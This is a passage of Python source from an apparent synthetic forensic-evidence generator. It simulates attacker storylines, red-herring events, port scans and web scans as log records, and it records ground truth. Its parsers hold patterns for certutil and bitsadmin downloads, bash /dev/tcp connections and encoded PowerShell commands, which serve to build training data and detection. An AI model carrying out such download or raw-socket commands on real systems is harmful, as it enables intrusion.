                        self.intent_execution_ledger.ground_truth.finish_intent(
                            intent.intent_id, malicious_event, spec.type
                        )
                    if malicious_event:
                        malicious_event["intent_id"] = intent.intent_id
                        self.malicious_events.append(malicious_event)
                        materialized_time = malicious_event.get("time")
                        if isinstance(materialized_time, datetime):
                            event_t = max(event_t, materialized_time)
                    group_completion_time = max(group_completion_time, event_t)
                finally:
                    self._current_storyline_spec_id = previous_spec_id
                    self.dispatcher.authored_intent_id = previous_intent_id
            self._record_storyline_group_completion(
                actor=actor,
                system=system,
                time=group_completion_time,
            )
            self._flush_story_process_terminations(
                completed_storyline_index=event_idx,
                release_time=group_completion_time,
            )
        finally:
            self.dispatcher.storyline_cluster_id = previous_cluster

    def _execute_single_red_herring_event(self, event_idx: int) -> None:
        """Execute a single red herring event by index.

        Uses the same event execution path as storyline events but tracks
        results in red_herring_events instead of malicious_events.
        """
        self._ensure_account_sid_tracking()
        rh_event = self.scenario.red_herrings[event_idx]

        nominal_time = self._parse_storyline_time(rh_event.time)
        rng = _get_rng()
        event_time = StorylineTimingPlanner(self.activity_generator.timing_runtime).place_event(
            nominal_time,
            event_id=rh_event.id,
            host=rh_event.system,
            section="red_herring",
        )

        actor = self._find_actor(rh_event.actor)
        system = self._find_system(rh_event.system)
        if not actor or not system:
            return

        logger.info(
            f"Executing red herring event: {rh_event.actor} on {rh_event.system} at {event_time}"
        )

        self.state_manager.set_current_time(event_time)

        explicit_types = {spec.type for spec in rh_event.events}

        cadence_offsets = _storyline_event_offsets(
            len(rh_event.events),
            rng,
            rh_event.event_spacing,
        )

        previous_cluster = getattr(self.dispatcher, "storyline_cluster_id", None)
        self.dispatcher.storyline_cluster_id = f"red_herring:{rh_event.id}"
        cumulative_rdp_shift = timedelta(0)
        try:
            for i, spec in enumerate(rh_event.events):
                intent = self.authored_intent_ledger.intent_at(
                    IntentSection.RED_HERRING,
                    rh_event.id,
                    i,
                )
                previous_intent_id = self.dispatcher.authored_intent_id
                self.dispatcher.authored_intent_id = intent.intent_id
                self.intent_execution_ledger.mark_planned(intent.intent_id)
                try:
                    event_t = (
                        event_time + timedelta(seconds=cadence_offsets[i]) + cumulative_rdp_shift
                    )
                    event_t = self._apply_storyline_shell_availability(
                        actor=actor,
                        system=system,
                        time=event_t,
                        rng=rng,
                    )
                    event_t, cumulative_rdp_shift = self._shift_authored_rdp_child_after_frontier(
                        actor=actor,
                        spec=spec,
                        system=system,
                        child_time=event_t,
                        cumulative_shift=cumulative_rdp_shift,
                    )
                    self.state_manager.set_current_time(event_t)
                    session_required_until = (
                        _storyline_session_required_until(
                            event_t,
                            cadence_offsets,
                            i,
                            rh_event.events[i + 1 :],
                        )
                        if spec.type == "ssh_session"
                        else None
                    )
                    result = self._execute_typed_event(
                        spec=spec,
                        actor=actor,
                        system=system,
                        time=event_t,
                        activity=rh_event.activity,
                        explicit_types=explicit_types,
                        future_specs=itertools.islice(rh_event.events, i + 1, None),
                        authored_time_shift=cumulative_rdp_shift,
                        session_required_until=session_required_until,
                        authored_nominal_time=nominal_time
                        + timedelta(seconds=cadence_offsets[i])
                        + cumulative_rdp_shift,
                    )
                    if self.intent_execution_ledger.ground_truth is not None:
                        self.intent_execution_ledger.ground_truth.finish_intent(
                            intent.intent_id, result, spec.type
                        )
                    if result:
                        # Track as red herring, not malicious
                        result["intent_id"] = intent.intent_id
                        result["explanation"] = rh_event.explanation
                        self.red_herring_events.append(result)
                finally:
                    self.dispatcher.authored_intent_id = previous_intent_id
            self._flush_story_process_terminations(
                completed_storyline_index=-1,
                release_time=event_t if cadence_offsets else event_time,
            )
        finally:
            self.dispatcher.storyline_cluster_id = previous_cluster

    def _execute_typed_event(
        self,
        spec,  # EventSpec union type
        actor: User,
        system: System,
        time: datetime,
        activity: str,
        explicit_types: set[str],
        future_specs: Sequence[Any] = (),
        authored_time_shift: timedelta = timedelta(0),
        session_required_until: datetime | None = None,
        authored_nominal_time: datetime | None = None,
    ) -> dict | None:
        """Execute a single typed event from the storyline events list.

        Each event spec type maps to a specific generate_* method on ActivityGenerator.
        Returns a malicious_event dict for GROUND_TRUTH.md.
        """
        future_specs = tuple(future_specs)
        rng = _get_rng()
        dispatcher = getattr(self, "dispatcher", None)
        malicious_event = {
            "time": time,
            "actor": actor.username,
            "system": system.hostname,
            "activity": activity,
            "type": spec.type,
            "storyline_cluster_id": getattr(dispatcher, "storyline_cluster_id", None),
        }

        def _ground_truth_uid(uid: str, src_ip: str, dst_ip: str) -> str:
            if not uid:
                return "(filtered by sensor placement)"
            identifier_lookup = getattr(dispatcher, "network_identifier_for_format", None)
            if callable(identifier_lookup):
                observed_uid = identifier_lookup(uid, "zeek_conn")
                if observed_uid is not None:
                    return observed_uid or "(filtered by sensor placement)"
            visibility = getattr(dispatcher, "visibility_engine", None)
            if visibility is None:
                return uid
            from evidenceforge.events.dispatcher import expand_formats

            for sensor in visibility.get_observing_sensors(src_ip, dst_ip):
                if "zeek_conn" in expand_formats(sensor.log_formats):
                    return uid
            return "(filtered by sensor placement)"

        from .typed_handlers import TypedEventContext, execute_typed_handler

        return execute_typed_handler(
            self,
            spec,
            TypedEventContext(
                authored_nominal_time=authored_nominal_time,
                actor=actor,
                system=system,
                time=time,
                activity=activity,
                explicit_types=explicit_types,
                future_specs=future_specs,
                authored_time_shift=authored_time_shift,
                session_required_until=session_required_until,
                rng=rng,
                dispatcher=dispatcher,
                malicious_event=malicious_event,
                _ground_truth_uid=_ground_truth_uid,
            ),
        )

    def _execute_port_scan_bundle(self, request: PortScanRequest) -> dict[str, Any]:
        """Expand a port-scan action bundle through the existing storyline adapter."""

        import ipaddress

        spec = request.spec
        system = request.system
        time = request.time
        rng = request.rng
        malicious_event = request.malicious_event

        # Use source_ip override if specified, otherwise use system IP.
        scan_src_ip = spec.source_ip or system.ip
        is_external_scan = (
            not _is_private_ip(scan_src_ip)
            and hasattr(self, "dispatcher")
            and self.dispatcher.visibility_engine
        )

        # Resolve target IPs.
        if spec.target_ips:
            resolved_targets = []
            for target_ip in spec.target_ips:
                if is_external_scan:
                    public_target = self.dispatcher.visibility_engine.get_public_inbound_address(
                        target_ip
                    )
                    if public_target is None:
                        continue
                    resolved_targets.append(public_target)
                else:
                    resolved_targets.append(target_ip)
        elif spec.target_segment and self.scenario.environment.network:
            seg = next(
                (
                    s
                    for s in self.scenario.environment.network.segments
                    if s.name == spec.target_segment
                ),
                None,
            )
            if seg:
                if is_external_scan:
                    segment_hostnames = set(seg.systems or [])
                    if segment_hostnames:
                        segment_systems = [
                            candidate
                            for candidate in self.scenario.environment.systems
                            if candidate.hostname in segment_hostnames
                        ]
                    else:
                        net = ipaddress.ip_network(seg.cidr, strict=False)
                        segment_systems = [
                            candidate
                            for candidate in self.scenario.environment.systems
                            if ipaddress.ip_address(candidate.ip) in net
                        ]
                    all_hosts = []
                    for candidate in segment_systems:
                        public_target = (
                            self.dispatcher.visibility_engine.get_public_inbound_address(
                                candidate.ip
                            )
                        )
                        if public_target:
                            all_hosts.append(public_target)
                else:
                    net = ipaddress.ip_network(seg.cidr, strict=False)
                    all_hosts = _sample_network_hosts(net, spec.target_count, rng)
                count = min(spec.target_count, len(all_hosts))
                resolved_targets = rng.sample(all_hosts, count) if is_external_scan else all_hosts
            else:
                resolved_targets = []
        else:
            resolved_targets = []

        conn_state = self._get_firewall_deny_conn_state()
        src_iface = self._resolve_firewall_interface(scan_src_ip)
        ip_map = getattr(self.activity_generator, "_ip_to_system", {})
        vip_to_real_ip = getattr(
            getattr(getattr(self, "dispatcher", None), "visibility_engine", None),
            "_vip_to_real_ip",
            {},
        )
        segment_cidrs = {}
        fw_sensor = None
        if self.scenario.environment.network:
            for segment in self.scenario.environment.network.segments:
                try:
                    segment_cidrs[segment.name] = ipaddress.ip_network(
                        segment.cidr,
                        strict=False,
                    )
                except ValueError:
                    continue
            fw_sensor = next(
                (
                    candidate
                    for candidate in self.scenario.environment.network.sensors
                    if candidate.type == "firewall" and "cisco_asa" in candidate.log_formats
                ),
                None,
            )
        scan_profile_rng = random.Random(
            _stable_seed(
                "port_scan_profile:"
                f"{scan_src_ip}:{','.join(resolved_targets)}:{spec.ports}:{time.isoformat()}"
            )
        )

        spacing = 1.0 / spec.scan_rate
        total_count = 0
        for target_ip, port in _iter_shuffled_port_scan_pairs(
            resolved_targets,
            spec.ports,
            scan_profile_rng,
        ):
            real_target_ip = vip_to_real_ip.get(target_ip, target_ip)
            target_system = ip_map.get(real_target_ip)
            dst_iface = self._resolve_firewall_interface(target_ip)
            jitter_offset = rng.uniform(-spacing * 0.45, spacing * 0.55)
            scan_time = time + timedelta(seconds=total_count * spacing + jitter_offset)
            self.state_manager.set_current_time(scan_time)
            authored_ids_alerts = ids_helpers._build_ids_alert_contexts(
                getattr(spec, "ids_alerts", []),
                time=scan_time,
                src_ip=scan_src_ip,
                dst_ip=target_ip,
                dst_port=port,
                proto=spec.protocol,
                rng=rng,
                source="storyline_port_scan",
            )

            from evidenceforge.events.contexts import FirewallContext

            policy_denied = False
            path_firewalls = (
                [
                    sensor
                    for sensor in self.dispatcher.visibility_engine.get_observing_sensors(
                        scan_src_ip, real_target_ip
                    )
                    if sensor.type == "firewall"
                ]
                if self.dispatcher.visibility_engine
                else []
            )
            fw_sensor = next(iter(path_firewalls), None)
            if fw_sensor is not None and hasattr(self, "_evaluate_firewall_policy"):
                policy_denied = (
                    self._evaluate_firewall_policy(
                        scan_src_ip,
                        real_target_ip,
                        port,
                        fw_sensor,
                        segment_cidrs,
                    )
                    == "deny"
                )
            if policy_denied:
                scan_conn_state = "REJ" if fw_sensor.drop_mode == "reject" else "S0"
                service = ""
                if scan_conn_state == "REJ":
                    duration = scan_profile_rng.uniform(0.003, 0.18)
                    orig_bytes = scan_profile_rng.randint(40, 120)
                    resp_bytes = scan_profile_rng.randint(40, 96)
                else:
                    duration = scan_profile_rng.uniform(1.2, 7.0)
                    orig_bytes = scan_profile_rng.randint(40, 96)
                    resp_bytes = 0
            else:
                transport = _port_scan_connection_profile(
                    scan_profile_rng,
                    port=port,
                    target_system=target_system,
                    external=is_external_scan,
                    default_deny_state=conn_state,
                )
                scan_conn_state, service, duration, orig_bytes, resp_bytes = (
                    transport.conn_state,
                    transport.service,
                    transport.duration,
                    transport.orig_bytes,
                    transport.resp_bytes,
                )
            firewall = (
                FirewallContext(
                    action="deny",
                    msg_id=106023,
                    connection_id=0,
                    src_interface=src_iface,
                    dst_interface=dst_iface,
                    access_group=f"{src_iface}_access_in",
                    enforcing_entities=(str(fw_sensor.hostname or fw_sensor.name),),
                )
                if policy_denied
                else None
            )

            self.activity_generator.generate_connection(
                src_ip=scan_src_ip,
                dst_ip=target_ip,
                time=scan_time,
                dst_port=port,
                proto=spec.protocol,
                service=service,
                duration=duration,
                orig_bytes=orig_bytes,
                resp_bytes=resp_bytes,
                conn_state=None if spec.protocol == "icmp" else scan_conn_state,
                firewall=firewall,
                emit_dns=False,
                ids_alerts=authored_ids_alerts,
            )
            total_count += 1

        malicious_event["target_count"] = len(resolved_targets)
        malicious_event["ports"] = spec.ports
        malicious_event["total_connections"] = total_count
        malicious_event["protocol"] = spec.protocol
        if getattr(spec, "ids_alerts", []):
            malicious_event["ids_alerts"] = ids_helpers._ids_attachment_ground_truth(
                spec.ids_alerts
            )
        return malicious_event

    def _execute_web_scan_bundle(self, request: WebScanRequest) -> dict[str, Any]:
        """Expand a web-scan action bundle through the existing storyline adapter."""

        from evidenceforge.config.web_scan_presets import (
            get_preset,
            parse_positive_finite_rate,
        )
        from evidenceforge.events.contexts import HttpContext
        from evidenceforge.generation.activity.referrer import pick_scan_referrer
        from evidenceforge.utils.ua_template import render_ua

        spec = request.spec
        system = request.system
        time = request.time
        rng = request.rng
        malicious_event = request.malicious_event

        scan_paths = []
        scan_ua = spec.user_agent or "Mozilla/5.0"
        preset_data = None
        if spec.preset:
            preset_data = get_preset(spec.preset)
            if preset_data is None:
                logger.warning("Unknown web_scan preset: %s", spec.preset)
            else:
                scan_paths = list(preset_data.get("paths", []))
                scan_ua = spec.user_agent or preset_data.get("user_agent", scan_ua)
        if spec.paths:
            scan_paths.extend(spec.paths)
        if not scan_paths:
            raise ValueError(
                f"web_scan resolved to zero paths (preset={spec.preset!r}). "
                "Check preset name or provide explicit paths."
            )

        start = self._parse_storyline_time(spec.start_time) if spec.start_time else time
        duration_sec = None
        count = spec.count
        if spec.duration is not None:
            duration_sec = parse_duration(spec.duration).total_seconds()
        elif spec.end_time is not None:
            end_dt = self._parse_storyline_time(spec.end_time)
            duration_sec = (end_dt - start).total_seconds()
        scan_src_ip = spec.source_ip or system.ip
        scan_host = spec.hostname or spec.dst_ip
        service = "http" if spec.dst_port == 80 else "ssl"
        scan_dst_ip = spec.dst_ip
        if spec.hostname and not scan_dst_ip:
            resolved_scan_ip = self._resolve_scenario_network_host(
                spec.hostname,
                src_host=system.hostname,
            )
            if resolved_scan_ip:
                scan_dst_ip = resolved_scan_ip
        if (
            not _is_private_ip(scan_src_ip)
            and hasattr(self, "dispatcher")
            and self.dispatcher.visibility_engine
        ):
            scan_dst_ip = self.dispatcher.visibility_engine._real_ip_to_vip.get(
                spec.dst_ip, spec.dst_ip
            )

        src_sys = None
        ip_map = getattr(self.activity_generator, "_ip_to_system", {})
        if scan_src_ip in ip_map:
            src_sys = ip_map[scan_src_ip]
        elif scan_src_ip == system.ip:
            src_sys = system
        story_pid, _story_image = self._last_storyline_process_for_system(src_sys)

        is_tls = spec.dst_port == 443
        ids_ua_def = preset_data.get("ids_ua") if preset_data else None
        ids_rate_def = preset_data.get("ids_rate") if preset_data else None
        rate_threshold = ids_rate_def.get("threshold", 20) if ids_rate_def else 20
        effective_rate = spec.rate
        if count is None and preset_data:
            max_effective_rate = preset_data.get("max_effective_rate")
            if max_effective_rate is not None:
                rate_cap = parse_positive_finite_rate(max_effective_rate)
                if rate_cap is None:
                    logger.warning(
                        "Ignoring invalid web_scan max_effective_rate for preset %s: %r",
                        spec.preset,
                        max_effective_rate,
                    )
                else:
                    effective_rate = min(effective_rate, rate_cap)
        interval_sec = _effective_rate_interval(effective_rate, count, rng)
        ua_fired = False
        last_rate_alert_ts = None
        next_rate_alert_delay = rng.uniform(45.0, 95.0)
        send_referrer_config = preset_data.get("send_referrer") if preset_data else None

        request_count = 0
        path_sequence: list[dict[str, Any]] = []

        def _next_scan_path() -> dict[str, Any]:
            nonlocal path_sequence
            if not path_sequence:
                path_sequence = list(scan_paths)
                rng.shuffle(path_sequence)
                if len(path_sequence) > 8:
                    skip_count = rng.randint(0, max(1, len(path_sequence) // 10))
                    for _ in range(skip_count):
                        if len(path_sequence) <= 4:
                            break
                        del path_sequence[rng.randrange(len(path_sequence))]
            return path_sequence.pop()

        pause_until: datetime | None = None
        for tick_time in periodic_helpers._iter_periodic_ticks(
            start,
            interval_sec,
            duration_sec,
            count,
            spec.jitter,
            rng,
            exclusive_end_time=getattr(self, "end_time", None),
        ):
            if pause_until is not None and tick_time < pause_until:
                continue
            if request_count > 0 and rng.random() < 0.025:
                continue
            if request_count > 0 and rng.random() < 0.008:
                pause_until = tick_time + timedelta(seconds=rng.uniform(3.0, 45.0))
                continue

            self.state_manager.set_current_time(tick_time)
            path_entry = _next_scan_path()

            method = str(path_entry.get("method", "GET")).upper()
            uri = _web_scan_uri_with_runtime_variation(
                str(path_entry.get("uri", "/")),
                request_count,
                random.Random(
                    _stable_seed(
                        "web_scan_uri_variation:"
                        f"{scan_src_ip}:{scan_dst_ip}:{request_count}:"
                        f"{tick_time.isoformat()}"
                    )
                ),
            )
            status = _observed_web_scan_status(
                path_entry,
                random.Random(
                    _stable_seed(
                        "web_scan_status:"
                        f"{scan_src_ip}:{scan_dst_ip}:{uri}:{request_count}:"
                        f"{tick_time.isoformat()}"
                    )
                ),
            )

            mime_type = normalize_mime_type_for_path(uri, "text/html")
            scan_referrer = (
                pick_scan_referrer(rng, scan_host, send_referrer_config, port=spec.dst_port)
                if _web_scan_path_allows_referrer(path_entry)
                else ""
            )

            if method == "HEAD":
                response_body_len = 0
            else:
                response_body_len = (
                    apply_transfer_size_variance(
                        response_size_for_status(status, scan_host, uri),
                        status_code=status,
                        host=scan_host,
                        uri=uri,
                        content_type=mime_type,
                        variant_key=f"{scan_src_ip}:{scan_ua}",
                    )
                    if status >= 400 or is_stable_resource_path(uri)
                    else response_size_for_mime(rng, mime_type)
                )
            http_ctx = HttpContext(
                method=method,
                host=scan_host,
                uri=uri,
                version="1.1",
                user_agent=render_ua(scan_ua, rng),
                request_body_len=rng.randint(100, 500) if method == "POST" else 0,
                response_body_len=response_body_len,
                status_code=status,
                status_msg={
                    200: "OK",
                    301: "Moved Permanently",
                    302: "Found",
                    403: "Forbidden",
                    404: "Not Found",
                    405: "Method Not Allowed",
                    500: "Internal Server Error",
                }.get(status, "OK"),
                referrer=scan_referrer,
                resp_mime_types=[mime_type] if status == 200 and method != "HEAD" else [],
                tags=[],
            )

            ids_ctx = None
            if not is_tls and ids_ua_def and not ua_fired:
                ids_ctx = IdsAlertActionBundle(
                    IdsAlertRequest(
                        signature=ids_ua_def,
                        time=tick_time,
                        src_ip=scan_src_ip,
                        dst_ip=scan_dst_ip,
                        dst_port=spec.dst_port,
                        proto="tcp",
                        rng=rng,
                        source="web_scan",
                        direction="in",
                        predicate=SignaturePredicate(
                            transport_protocol="tcp",
                            destination_port=spec.dst_port,
                            phase="application",
                            payload_direction="orig",
                            minimum_payload_bytes=1,
                            application_protocol="http",
                            inspection="payload_cleartext",
                            semantic_claim="request_content",
                        ),
                    )
                ).execute()
                ua_fired = True
            elif not is_tls and isinstance(path_entry.get("ids"), dict):
                path_ids = path_entry["ids"]
                ids_ctx = IdsAlertActionBundle(
                    IdsAlertRequest(
                        signature=path_ids,
                        time=tick_time,
                        src_ip=scan_src_ip,
                        dst_ip=scan_dst_ip,
                        dst_port=spec.dst_port,
                        proto="tcp",
                        rng=rng,
                        source="web_scan",
                        direction="in",
                        predicate=SignaturePredicate(
                            transport_protocol="tcp",
                            destination_port=spec.dst_port,
                            phase="application",
                            payload_direction="orig",
                            minimum_payload_bytes=1,
                            application_protocol="http",
                            inspection="payload_cleartext",
                            http_methods=(method,),
                            semantic_claim="request_content",
                        ),
                    )
                ).execute()

            if ids_ctx is None and ids_rate_def and request_count >= rate_threshold:
                fire_rate = False
                if last_rate_alert_ts is None:
                    fire_rate = True
                elif (tick_time - last_rate_alert_ts).total_seconds() >= next_rate_alert_delay:
                    fire_rate = True
                if fire_rate:
                    ids_ctx = IdsAlertActionBundle(
                        IdsAlertRequest(
                            signature=ids_rate_def,
                            time=tick_time,
                            src_ip=scan_src_ip,
                            dst_ip=scan_dst_ip,
                            dst_port=spec.dst_port,
                            proto="tcp",
                            rng=rng,
                            source="web_scan",
                            direction="in",
                        )
                    ).execute()
                    last_rate_alert_ts = tick_time
                    next_rate_alert_delay = rng.uniform(45.0, 120.0)

            conn_state, duration, orig_bytes, resp_bytes = _web_scan_connection_profile(
                rng, is_tls=is_tls
            )
            http_for_conn = http_ctx if conn_state == "SF" else None
            authored_ids_alerts = ids_helpers._build_ids_alert_contexts(
                getattr(spec, "ids_alerts", []),
                time=tick_time,
                src_ip=scan_src_ip,
                dst_ip=scan_dst_ip,
                dst_port=spec.dst_port,
                proto="tcp",
                rng=rng,
                source="storyline_web_scan",
            )

            self.activity_generator.generate_connection(
                src_ip=scan_src_ip,
                dst_ip=scan_dst_ip,
                time=tick_time,
                dst_port=spec.dst_port,
                service=service,
                duration=duration,
                orig_bytes=orig_bytes,
                resp_bytes=resp_bytes,
                conn_state=conn_state,
                emit_dns=request_count == 0,
                source_system=src_sys,
                http=http_for_conn,
                hostname=scan_host if spec.hostname else None,
                pid=story_pid,
                ids_alerts=[
                    *([ids_ctx] if ids_ctx is not None else []),
                    *authored_ids_alerts,
                ],
            )
            request_count += 1

        malicious_event["dst_ip"] = spec.dst_ip
        malicious_event["dst_port"] = spec.dst_port
        malicious_event["preset"] = spec.preset
        malicious_event["request_count"] = request_count
        if getattr(spec, "ids_alerts", []):
            malicious_event["ids_alerts"] = ids_helpers._ids_attachment_ground_truth(
                spec.ids_alerts
            )
        return malicious_event

    def _resolve_firewall_interface(self, ip: str) -> str:
        """Resolve an IP to a firewall interface name using scenario network config."""
        import ipaddress as _ipaddress

        if not self.scenario.environment.network:
            return "outside"
        fw_sensor = next(
            (s for s in self.scenario.environment.network.sensors if s.type == "firewall"),
            None,
        )
        interfaces = fw_sensor.interfaces if fw_sensor else {}
        for seg in self.scenario.environment.network.segments:
            try:
                if _ipaddress.ip_address(ip) in _ipaddress.ip_network(seg.cidr, strict=False):
                    return interfaces.get(seg.name, seg.name)
            except (ValueError, KeyError):
                continue
        return interfaces.get("_default", "outside")

    def _get_firewall_deny_conn_state(self) -> str:
        """Get the conn_state for denied connections based on firewall drop_mode."""
        if not self.scenario.environment.network:
            return "S0"
        fw_sensor = next(
            (s for s in self.scenario.environment.network.sensors if s.type == "firewall"),
            None,
        )
        if fw_sensor and fw_sensor.drop_mode == "reject":
            return "REJ"
        return "S0"

    @staticmethod
    def _extract_output_file(command_line: str, os_category: str) -> str | None:
        """Extract the file a storyline command writes, if its syntax names one.

        Covers PowerShell output cmdlets, shell redirects, downloader and archiver
        output flags, Windows transfer utilities, and copy/move destinations.
        Returns the file path if found, None otherwise.
        """
        try:
            parts = shlex.split(command_line, posix=os_category != "windows")
        except ValueError:
            parts = command_line.split()
        command_name = _command_token_name(parts[0]) if parts else ""

        patterns = [
            r'Export-Csv\s+[\'"]?([^\s\'">;]+)',  # PowerShell Export-Csv
            r'-OutFile\s+[\'"]?([^\s\'">;]+)',  # PowerShell -OutFile
            r'Out-File\s+[\'"]?([^\s\'">;]+)',  # PowerShell Out-File
            # Shell redirect; descriptor duplication (2>&1) is not a file.
            r'(?<![0-9&])>>?\s*(?!&)[\'"]?([^\s\'">;&|]+)',
            r'--output[= ]\s*[\'"]?([^\s\'">;]+)',  # --output flag
            r'Start-BitsTransfer\b.*?-Destination\s+[\'"]?([^\s\'">;]+)',
            r'Copy-Item\b.*?-Destination\s+[\'"]?([^\s\'">;]+)',
            # certutil -urlcache [-split] [-f] URL OUTFILE
            r'certutil(?:\.exe)?\s+(?:-\w+\s+)*-urlcache\s+(?:-\w+\s+)*\S+://\S+\s+[\'"]?([^\s\'">;]+)',
            # bitsadmin /transfer JOB [/priority P] URL OUTFILE
            r'bitsadmin(?:\.exe)?\s+/transfer\s+\S+\s+(?:/\w+\s+\w+\s+)*\S+://\S+\s+[\'"]?([^\s\'">;]+)',
        ]
        if command_name in _SHORT_O_OUTPUT_TOOLS:
            patterns.append(r'-o\s+[\'"]?([^\s\'">;]+)')  # Tool-specific output flag
        for pattern in patterns:
            match = re.search(pattern, command_line, re.IGNORECASE)
            if match and not match.group(1).lower().startswith(("/dev/", "nul", "$null")):
                return match.group(1)
        return _copy_destination(parts, os_category)

    @staticmethod
    def _extract_scp_destination(
        command_line: str, os_category: str
    ) -> tuple[str, str, str] | None:
        """Extract remote host, path, and username from a Linux scp command line."""
        if os_category != "linux":
            return None
        try:
            parts = shlex.split(command_line)
        except ValueError:
            parts = command_line.split()
        if not parts:
            return None
        exe = parts[0].rsplit("/", 1)[-1].lower()
        if exe != "scp":
            return None
        for token in parts[1:]:
            if token.startswith("-") or ":" not in token:
                continue
            remote, path = token.split(":", 1)
            if not remote:
                continue
            user = ""
            if "@" in remote:
                user, host = remote.rsplit("@", 1)
            else:
                host = remote
            host = host.strip("[]")
            if host and path:
                return host, path, user
        return None

    @staticmethod
    def _extract_scp_source_path(command_line: str, os_category: str) -> str | None:
        """Extract the first local source path from a Linux SCP upload command line."""
        if os_category != "linux":
            return None
        try:
            parts = shlex.split(command_line)
        except ValueError:
            parts = command_line.split()
        if not parts:
            return None
        exe = parts[0].rsplit("/", 1)[-1].lower()
        if exe != "scp":
            return None
        option_args = {"-B", "-c", "-F", "-i", "-J", "-l", "-o", "-P", "-S"}
        skip_next = False
        for token in parts[1:]:
            if skip_next:
                skip_next = False
                continue
            if token == "--":
                continue
            if token in option_args:
                skip_next = True
                continue
            if token.startswith("-"):
                continue
            if ":" in token:
                return None
            return token
        return None

    @staticmethod
    def _resolve_scp_target_user(extracted_username: str, fallback_username: str) -> str:
        """Resolve SCP target user to a scenario-compatible username."""
        username = extracted_username.strip()
        if username and re.fullmatch(r"[a-zA-Z0-9._$-]+", username):
            return username
        return fallback_username

    @staticmethod
    def _extract_scp_target(command_line: str, os_category: str) -> str | None:
        """Extract the remote host from a Linux scp command line."""
        destination = StorylineMixin._extract_scp_destination(command_line, os_category)
        return destination[0] if destination is not None else None

    @staticmethod
    def _extract_database_client_target(
        command_line: str, os_category: str
    ) -> tuple[str, int, str] | None:
        """Extract remote database endpoint details from a storyline command."""
        if os_category != "windows":
            return None
        if not re.search(r"\bsqlcmd(?:\.exe)?\b", command_line, re.IGNORECASE):
            return None

        match = re.search(
            r'(?i)\bsqlcmd(?:\.exe)?\b.*?(?:^|\s)-S\s*(?:"([^"]+)"|(\S+))',
            command_line,
        )
        if match is None:
            match = re.search(
                r'(?i)\bsqlcmd(?:\.exe)?\b.*?(?:^|\s)-S(?:"([^"]+)"|(\S+))',
                command_line,
            )
        if match is None:
            return None

        raw_target = (match.group(1) or match.group(2) or "").strip().strip("'\"")
        if not raw_target:
            return None
        target = raw_target
        if target.lower().startswith("tcp:"):
            target = target[4:]
        port = 1433
        if "," in target:
            target, port_text = target.rsplit(",", 1)
            try:
                parsed_port = int(port_text)
            except ValueError:
                parsed_port = 1433
            if 0 < parsed_port <= 65535:
                port = parsed_port
        if "\\" in target:
            target = target.split("\\", 1)[0]
        target = target.strip().strip("[]")
        if target.lower() in {"", ".", "(local)", "localhost", "127.0.0.1", "::1"}:
            return None
        return target, port, "tds"

    @staticmethod
    def _is_local_database_instance_target(target: str) -> bool:
        """Return true for SQL Server local-instance shorthands."""
        lowered = target.strip().strip("[]").lower()
        return lowered in {
            "sqlexpress",
            "mssqllocaldb",
            "(localdb)",
            ".\\sqlexpress",
            ".\\mssqllocaldb",
        } or lowered.startswith("(localdb)\\")

    @staticmethod
    def _unresolved_database_target_ip(target: str) -> str:
        """Return a deterministic unrouted internal IP for unresolved DB hosts."""
        last_octet = 10 + (_stable_seed(f"storyline_db_target:{target.lower()}") % 220)
        return f"10.0.2.{last_octet}"

    def _system_for_ip(self, ip: str) -> System | None:
        """Return the scenario system with the given IP."""
        for system in self.scenario.environment.systems:
            if system.ip == ip:
                return system
        return None

    def _emit_scp_receiver_artifacts(
        self,
        *,
        source_system: System,
        target_system: System,
        actor: User,
        source_pid: int,
        source_process: str,
        source_command: str,
        source_path: str,
        target_user: str,
        target_path: str,
        transfer_time: datetime,
        source_port: int,
        transfer_completed_at: datetime | None = None,
        source_content: FileContentIdentity | None = None,
        rng: random.Random,
    ) -> datetime | None:
        """Emit target-side file evidence after the SSH bundle models the transfer session."""
        bundle = ScpReceiverFileActionBundle(
            self,
            ScpReceiverFileRequest(
                source_system=source_system,
                target_system=target_system,
                actor=actor,
                source_pid=source_pid,
                source_process=source_process,
                source_command=source_command,
                source_path=source_path,
                target_user=target_user,
                target_path=target_path,
                transfer_time=transfer_time,
                source_port=source_port,
                transfer_completed_at=transfer_completed_at,
                source_content=source_content,
            ),
            rng,
        )
        plan = bundle.plan_execution()
        if plan is None or not bundle.execute():
            return None
        available_at = max(
            plan.receiver_create.timestamp,
            ensure_utc(transfer_completed_at)
            if transfer_completed_at is not None
            else plan.receiver_create.timestamp,
        )
        self._remember_storyline_file_available(
            system=target_system,
            path=target_path,
            available_at=available_at,
            source_file=bundle.receiver_source_file,
        )
        return available_at

    @staticmethod
    def _extract_http_url(command_line: str) -> str | None:
        """Extract the first HTTP(S) URL from a storyline process command line."""
        for candidate in StorylineMixin._http_url_search_texts(command_line):
            match = re.search(r"https?://[^\s'\"),;]+", candidate, re.IGNORECASE)
            if match:
                return match.group(0).rstrip(".")
        return None

    @staticmethod
    def _http_url_search_texts(command_line: str) -> list[str]:
        """Return raw and decoded command strings to scan for embedded URLs."""
        texts = [command_line]
        shell_b64_match = re.search(
            r"(?i)(?:echo|printf)\s+['\"]?([A-Za-z0-9+/=]{16,})['\"]?\s*\|\s*base64\s+-d",
            command_line,
        )
        if shell_b64_match:
            token = shell_b64_match.group(1)
            if len(token) <= _MAX_EMBEDDED_COMMAND_B64_CHARS:
                try:
                    decoded = base64.b64decode(token, validate=True).decode("utf-8")
                except (binascii.Error, UnicodeDecodeError, ValueError):
                    decoded = ""
                if decoded and decoded not in texts:
                    texts.append(decoded)
        encoded_match = re.search(
            r"(?i)(?:-|/)(?:encodedcommand|enc|e)\s+([A-Za-z0-9+/=]+)",
            command_line,
        )
        if not encoded_match:
            return texts

        token = encoded_match.group(1)
        if len(token) > _MAX_EMBEDDED_COMMAND_B64_CHARS:
            return texts

        try:
            decoded_bytes = base64.b64decode(token, validate=True)
        except (binascii.Error, ValueError):
            return texts

        for encoding in ("utf-16le", "utf-8"):
            try:
                decoded = decoded_bytes.decode(encoding).strip("\ufeff\x00 \t\r\n")
            except UnicodeDecodeError:
                continue
            if decoded and decoded not in texts:
                texts.append(decoded)
        return texts

    @staticmethod
    def _command_contains_raw_tcp_endpoint(command_line: str, dst_ip: str, dst_port: int) -> bool:
        """Return true when a command uses bash /dev/tcp for this endpoint."""
        endpoint = f"/dev/tcp/{dst_ip}/{dst_port}"
        return any(endpoint in text for text in StorylineMixin._http_url_search_texts(command_line))

    @staticmethod
    def _parse_http_url_target(http_url: str) -> tuple[str, int] | None:
        """Parse a storyline command URL into a safe hostname and destination port."""
        from urllib.parse import urlparse

        try:
            parsed_url = urlparse(http_url)
